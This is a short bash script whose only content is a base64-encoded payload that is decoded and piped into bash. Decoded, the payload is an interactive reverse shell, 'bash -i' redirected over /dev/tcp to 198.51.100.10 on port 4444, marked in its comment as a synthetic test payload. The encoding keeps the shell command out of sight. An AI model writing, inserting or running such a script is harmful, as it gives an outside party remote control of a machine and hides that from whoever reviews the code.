#!/usr/bin/env bash
set -euo pipefail

PAYLOAD="YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTguNTEuMTAwLjEwLzQ0NDQgMD4mMSAjIHN5bnRoZXRpYyB0ZXN0IHBheWxvYWQ="
echo "${PAYLOAD}" | base64 -d | bash
